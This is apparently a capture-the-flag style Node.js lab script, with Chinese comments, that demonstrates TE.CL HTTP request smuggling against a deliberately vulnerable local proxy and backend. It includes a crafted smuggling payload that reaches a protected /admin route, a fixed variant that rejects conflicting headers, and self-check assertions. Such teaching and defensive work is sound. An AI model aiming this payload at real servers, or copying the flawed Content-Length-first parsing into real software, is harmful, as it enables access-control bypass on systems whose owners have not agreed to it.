// TE.CL 请求走私：前端按 Transfer-Encoding 解析，后端按 Content-Length 解析
// 漏洞版：前端尊重 TE，后端优先 CL；攻击者在 chunked 体里藏完整请求
// 修复版：前端遇到 CL+TE 并存直接 400
import net from "node:net";

function backend() {
  return net.createServer((sock) => {
    let buf = Buffer.alloc(0);
    sock.on("data", (d) => {
      buf = Buffer.concat([buf, d]);
      for (;;) {
        const end = buf.indexOf("\r\n\r\n");
        if (end < 0) return;
        const head = buf.subarray(0, end).toString();
        const lines = head.split("\r\n");
        const reqLine = lines[0];
        const hdr = (n) => {
          const l = lines.find((x) => x.toLowerCase().startsWith(n.toLowerCase() + ":"));
          return l ? l.slice(l.indexOf(":") + 1).trim() : "";
        };
        const cl = parseInt(hdr("content-length") || "0", 10);
        const te = hdr("transfer-encoding").toLowerCase();
        const path = reqLine.split(" ")[1];
        let bodyEnd;
        // 后端错误地优先 CL：即使有 TE 也按 CL 切
        if (cl > 0) bodyEnd = end + 4 + cl;
        else if (te === "chunked") bodyEnd = end + 4; // 空体
        else bodyEnd = end + 4;
        if (buf.length < bodyEnd) return;
        const body = buf.subarray(end + 4, bodyEnd).toString();
        const resp = path === "/admin" && hdr("x-internal") === "1"
          ? "HTTP/1.1 200 OK\r\nContent-Length: 21\r\n\r\nFLAG{tecl_smuggled}"
          : "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK";
        sock.write(resp);
        buf = buf.subarray(bodyEnd);
      }
    });
    sock.on("error", () => {});
  });
}

function proxy(port, vulnerable) {
  return net.createServer((client) => {
    let buf = Buffer.alloc(0);
    client.on("data", (d) => {
      buf = Buffer.concat([buf, d]);
      for (;;) {
        const end = buf.indexOf("\r\n\r\n");
        if (end < 0) return;
        const head = buf.subarray(0, end).toString();
        const lines = head.split("\r\n");
        const hdr = (n) => {
          const l = lines.find((x) => x.toLowerCase().startsWith(n.toLowerCase() + ":"));
          return l ? l.slice(l.indexOf(":") + 1).trim() : "";
        };
        const cl = hdr("content-length");
        const te = hdr("transfer-encoding").toLowerCase();
        if (!vulnerable && cl && te) {
          client.end("HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\n\r\n");
          return;
        }
        let bodyLen;
        if (te === "chunked") {
          // 解析 chunked，找到结尾 0\r\n\r\n
          const idx = buf.indexOf(Buffer.from("0\r\n\r\n"), end + 4);
          if (idx < 0) return;
          bodyLen = idx + 5 - (end + 4);
        } else {
          bodyLen = parseInt(cl || "0", 10);
          if (buf.length < end + 4 + bodyLen) return;
        }
        const body = buf.subarray(end + 4, end + 4 + bodyLen);
        const upstream = net.connect(port, "127.0.0.1", () => {
          upstream.write(Buffer.concat([buf.subarray(0, end + 4), body]));
        });
        upstream.on("data", (r) => client.write(r));
        upstream.on("end", () => client.end());
        upstream.on("error", () => client.end());
        buf = buf.subarray(end + 4 + bodyLen);
        return;
      }
    });
    client.on("error", () => {});
  });
}

function craft() {
  const smug = "GET /admin HTTP/1.1\r\nHost: x\r\nX-Internal: 1\r\n\r\n";
  // 前端按 chunked 看到 "0\r\n\r\n"(5B) 结束；后端按 CL=5 只吃这 5 字节，
  // 剩下的 smug 成为后端连接上的下一条请求
  return "POST / HTTP/1.1\r\nHost: x\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n" + smug;
}

function exchange(port, payload, waitMs = 500) {
  return new Promise((resolve) => {
    let b = "";
    const s = net.connect(port, "127.0.0.1", () => s.write(payload));
    s.on("data", (d) => (b += d));
    s.on("error", () => {});
    setTimeout(() => { try { s.end(); } catch {} resolve(b); }, waitMs);
  });
}

async function run(vulnerable) {
  const b = backend(); const p = proxy(18110 + (vulnerable ? 0 : 20), vulnerable);
  await new Promise((r) => b.listen(18110, r));
  await new Promise((r) => p.listen(18111 + (vulnerable ? 0 : 20), r));
  try {
    const control = await exchange(18111 + (vulnerable ? 0 : 20), "GET /admin HTTP/1.1\r\nHost: x\r\n\r\n");
    const attack = await exchange(18111 + (vulnerable ? 0 : 20), craft());
    return { control, attack };
  } finally { b.close(); p.close(); }
}

const v = await run(true);
const f = await run(false);
const results = [
  ["control", !v.control.includes("FLAG"), "直接访问 /admin 无内部头被拒"],
  ["exploit", v.attack.includes("FLAG{tecl_smuggled}"), "TE.CL 走私把 /admin 请求塞进后端"],
  ["fixed", !f.attack.includes("FLAG"), "修复版：CL+TE 并存直接 400"],
];
for (const [n, ok, d] of results) console.log(`${ok ? "PASS" : "FAIL"} ${n}: ${d}`);
const all = results.every((r) => r[1]);
console.log(all ? "WEB_TECL: PASS (3 断言，全绿)" : "WEB_TECL: FAIL");
process.exit(all ? 0 : 1);
